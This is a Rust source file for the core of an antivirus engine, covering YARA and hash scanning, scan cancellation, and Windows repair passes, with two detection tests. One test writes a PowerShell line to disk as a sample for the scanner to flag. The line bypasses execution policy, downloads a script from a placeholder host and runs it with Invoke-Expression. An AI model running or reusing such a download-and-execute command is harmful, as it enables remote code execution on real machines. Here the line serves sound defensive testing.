pub mod advanced_detectors;
pub mod ai_engine;
pub mod exclusions;
pub mod hardening;
pub mod network_shield;
pub mod pe_intel;
pub mod process_guard;
pub mod quarantine;
pub mod ransomware;
pub mod realtime;
pub mod scan_cache;
pub mod scanner;
pub mod self_defense;
pub mod trust;
pub mod usb_guard;
pub mod windows_repair;

use boreal::Scanner as YaraScanner;
use scan_cache::CleanScanCache;
use scanner::{compile_yara_scanner, EcoConfig, ScanMode, ScanProgress, ScanSummary, ThreatFinding};
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, RwLock};
use threat_db::ThreatDatabase;

pub const APP_VERSION: &str = env!("CARGO_PKG_VERSION");

struct FlagResetGuard(Arc<AtomicBool>);
impl Drop for FlagResetGuard {
    fn drop(&mut self) {
        self.0.store(false, Ordering::SeqCst);
    }
}

/// Central thread-safe Antivirus Engine state shared by the CLI and Tauri v2 backend.
pub struct AntivirusEngine {
    pub db: Arc<RwLock<Arc<ThreatDatabase>>>,
    pub yara: Arc<RwLock<Arc<YaraScanner>>>,
    pub yara_loaded_files: Arc<RwLock<usize>>,
    pub scan_cache: Arc<CleanScanCache>,
    pub scan_in_progress: Arc<AtomicBool>,
    pub db_updating: Arc<AtomicBool>,
    pub eco: Arc<RwLock<EcoConfig>>,
    pub exclusions: Arc<RwLock<exclusions::ExclusionsConfig>>,
    pub self_defense: Arc<self_defense::SelfDefenseGuard>,
    pub realtime: Arc<Mutex<realtime::RealtimeShield>>,
    pub ransomware: Arc<Mutex<ransomware::RansomwareShield>>,
    pub usb_guard: Arc<Mutex<usb_guard::UsbAutoGuard>>,
    pub repair_config: Arc<RwLock<windows_repair::AutoRepairConfig>>,
    pub repair_in_progress: Arc<AtomicBool>,
    pub last_repair_report: Arc<RwLock<Option<windows_repair::WindowsHealthReport>>>,
    pub total_repairs: Arc<AtomicUsize>,
    pub last_deep_repair_utc: Arc<Mutex<Option<i64>>>,
    pub recent_threats: Arc<RwLock<Vec<ThreatFinding>>>,
    pub active_scan_cancel: Arc<Mutex<Option<Arc<AtomicBool>>>>,
}

impl Default for AntivirusEngine {
    fn default() -> Self {
        Self::new()
    }
}

impl AntivirusEngine {
    pub fn new() -> Self {
        let db = Arc::new(ThreatDatabase::load_or_init());
        let compiled = compile_yara_scanner();
        Self {
            db: Arc::new(RwLock::new(db)),
            yara: Arc::new(RwLock::new(Arc::new(compiled.scanner))),
            yara_loaded_files: Arc::new(RwLock::new(compiled.loaded_rule_files)),
            scan_cache: Arc::new(CleanScanCache::load()),
            scan_in_progress: Arc::new(AtomicBool::new(false)),
            db_updating: Arc::new(AtomicBool::new(false)),
            eco: Arc::new(RwLock::new(EcoConfig::default())),
            exclusions: Arc::new(RwLock::new(exclusions::ExclusionsConfig::load())),
            self_defense: Arc::new(self_defense::SelfDefenseGuard::new()),
            realtime: Arc::new(Mutex::new(realtime::RealtimeShield::new())),
            ransomware: Arc::new(Mutex::new(ransomware::RansomwareShield::new())),
            usb_guard: Arc::new(Mutex::new(usb_guard::UsbAutoGuard::new())),
            repair_config: Arc::new(RwLock::new(windows_repair::AutoRepairConfig::load())),
            repair_in_progress: Arc::new(AtomicBool::new(false)),
            last_repair_report: Arc::new(RwLock::new(None)),
            total_repairs: Arc::new(AtomicUsize::new(0)),
            last_deep_repair_utc: Arc::new(Mutex::new(None)),
            recent_threats: Arc::new(RwLock::new(Vec::new())),
            active_scan_cancel: Arc::new(Mutex::new(None)),
        }
    }

    pub fn windows_repair_status(&self) -> windows_repair::WindowsRepairStatus {
        windows_repair::WindowsRepairStatus {
            config: self
                .repair_config
                .read()
                .map(|c| c.clone())
                .unwrap_or_default(),
            repair_in_progress: self.repair_in_progress.load(Ordering::Relaxed),
            last_report: self
                .last_repair_report
                .read()
                .ok()
                .and_then(|r| r.clone()),
            total_repairs_performed: self.total_repairs.load(Ordering::Relaxed),
        }
    }

    /// Execute a lossless Windows audit/repair pass with concurrency guard & deep-scan cooldown.
    pub fn run_windows_repair_pass(
        &self,
        auto_fix: bool,
        requested_deep_mode: windows_repair::DeepRepairMode,
    ) -> windows_repair::WindowsHealthReport {
        if self
            .repair_in_progress
            .compare_exchange(false, true, Ordering::SeqCst, Ordering::SeqCst)
            .is_err()
        {
            if let Ok(guard) = self.last_repair_report.read() {
                if let Some(existing) = guard.as_ref() {
                    return existing.clone();
                }
            }
            return windows_repair::audit_and_repair_windows(
                false,
                windows_repair::DeepRepairMode::None,
                false,
            );
        }

        let _repair_guard = FlagResetGuard(Arc::clone(&self.repair_in_progress));

        let cfg = self
            .repair_config
            .read()
            .map(|c| c.clone())
            .unwrap_or_default();

        let effective_deep_mode = match requested_deep_mode {
            windows_repair::DeepRepairMode::CheckAndRepairIfCorrupt => {
                let now = chrono::Utc::now().timestamp();
                let mut allow = trust::is_process_elevated();
                if allow {
                    if let Ok(mut last_guard) = self.last_deep_repair_utc.lock() {
                        if let Some(prev) = *last_guard {
                            if now - prev < 6 * 3600 {
                                allow = false;
                            }
                        }
                        if allow {
                            *last_guard = Some(now);
                        }
                    }
                }
                if allow {
                    windows_repair::DeepRepairMode::CheckAndRepairIfCorrupt
                } else {
                    windows_repair::DeepRepairMode::None
                }
            }
            other => other,
        };

        let report = windows_repair::audit_and_repair_windows(
            auto_fix,
            effective_deep_mode,
            cfg.auto_restart_explorer,
        );
        if report.issues_repaired > 0 {
            self.total_repairs
                .fetch_add(report.issues_repaired, Ordering::Relaxed);
        }
        if let Ok(mut guard) = self.last_repair_report.write() {
            *guard = Some(report.clone());
        }
        report
    }

    pub fn reload_yara(&self) -> usize {
        let compiled = compile_yara_scanner();
        let count = compiled.loaded_rule_files;
        if let Ok(mut y) = self.yara.write() {
            *y = Arc::new(compiled.scanner);
        }
        if let Ok(mut c) = self.yara_loaded_files.write() {
            *c = count;
        }
        self.scan_cache.clear();
        count
    }

    pub fn record_threat(&self, finding: ThreatFinding) {
        if let Ok(mut list) = self.recent_threats.write() {
            list.insert(0, finding);
            if list.len() > 200 {
                list.truncate(200);
            }
        }
    }

    pub fn dismiss_threat(&self, file_path: &str) {
        if let Ok(mut list) = self.recent_threats.write() {
            list.retain(|t| t.file_path != file_path);
        }
    }

    pub fn run_scan<F>(
        &self,
        mode: ScanMode,
        custom_paths: Vec<PathBuf>,
        auto_quarantine: bool,
        on_progress: F,
    ) -> anyhow::Result<ScanSummary>
    where
        F: FnMut(ScanProgress) + Send,
    {
        if self
            .scan_in_progress
            .compare_exchange(false, true, Ordering::SeqCst, Ordering::SeqCst)
            .is_err()
        {
            anyhow::bail!("Сканирование уже выполняется");
        }
        let _scan_guard = FlagResetGuard(Arc::clone(&self.scan_in_progress));

        struct CancelClearGuard(Arc<Mutex<Option<Arc<AtomicBool>>>>);
        impl Drop for CancelClearGuard {
            fn drop(&mut self) {
                if let Ok(mut g) = self.0.lock() {
                    *g = None;
                }
            }
        }

        let targets = match mode {
            ScanMode::Quick => scanner::quick_scan_paths(),
            ScanMode::Full => scanner::full_scan_paths(),
            ScanMode::Custom | ScanMode::SingleFile => custom_paths,
        };

        let cancel = Arc::new(AtomicBool::new(false));
        if let Ok(mut guard) = self.active_scan_cancel.lock() {
            *guard = Some(Arc::clone(&cancel));
        }
        let _cancel_guard = CancelClearGuard(Arc::clone(&self.active_scan_cancel));

        let db = Arc::clone(&*self.db.read().map_err(|_| anyhow::anyhow!("DB lock poisoned"))?);
        let yara = Arc::clone(&*self.yara.read().map_err(|_| anyhow::anyhow!("YARA lock poisoned"))?);
        let rules_count = self.yara_loaded_files.read().map(|c| *c).unwrap_or(0);
        let eco = self.eco.read().map_err(|_| anyhow::anyhow!("Eco lock poisoned"))?.clone();

        let summary = scanner::run_scan_with_cache(
            mode,
            targets,
            &db,
            &yara,
            &eco,
            Some(&self.scan_cache),
            rules_count,
            auto_quarantine,
            cancel,
            on_progress,
        )?;

        for t in &summary.threats {
            self.record_threat(t.clone());
        }

        Ok(summary)
    }

    pub fn cancel_active_scan(&self) {
        if let Ok(guard) = self.active_scan_cancel.lock() {
            if let Some(ref flag) = *guard {
                flag.store(true, std::sync::atomic::Ordering::Relaxed);
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_eicar_detection_via_yara_and_hash() {
        let engine = AntivirusEngine::new();
        let eicar = scanner::eicar_test_bytes();

        let db = engine.db.read().unwrap();
        let yara = engine.yara.read().unwrap();
        let finding = scanner::scan_bytes(
            std::path::Path::new("eicar_memory_test.com"),
            &eicar,
            db.as_ref(),
            &yara,
            false,
        )
        .expect("EICAR must be detected");
        assert_eq!(finding.verdict, ai_engine::ThreatVerdict::Malicious);
        assert!(
            finding.yara_matches.iter().any(|r| r == "EICAR_Standard_Test_File"),
            "expected YARA rule match, got {:?}",
            finding.yara_matches
        );
    }

    #[test]
    fn test_ondisk_script_scan_detects_threat() {
        let engine = AntivirusEngine::new();
        let tmp = std::env::temp_dir().join("uv_ondisk_script_test.ps1");
        let payload = b"powershell -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA FromBase64String Net.WebClient DownloadString('http://example.invalid/x.ps1') Invoke-Expression";
        std::fs::write(&tmp, payload).unwrap();

        let db = engine.db.read().unwrap();
        let yara = engine.yara.read().unwrap();
        let finding = scanner::scan_single_file(&tmp, &db, &yara, 1024 * 1024, false)
            .expect("Suspicious PowerShell script on disk must be detected");
        assert_eq!(finding.verdict, ai_engine::ThreatVerdict::Malicious);
        let _ = std::fs::remove_file(&tmp);
    }
}
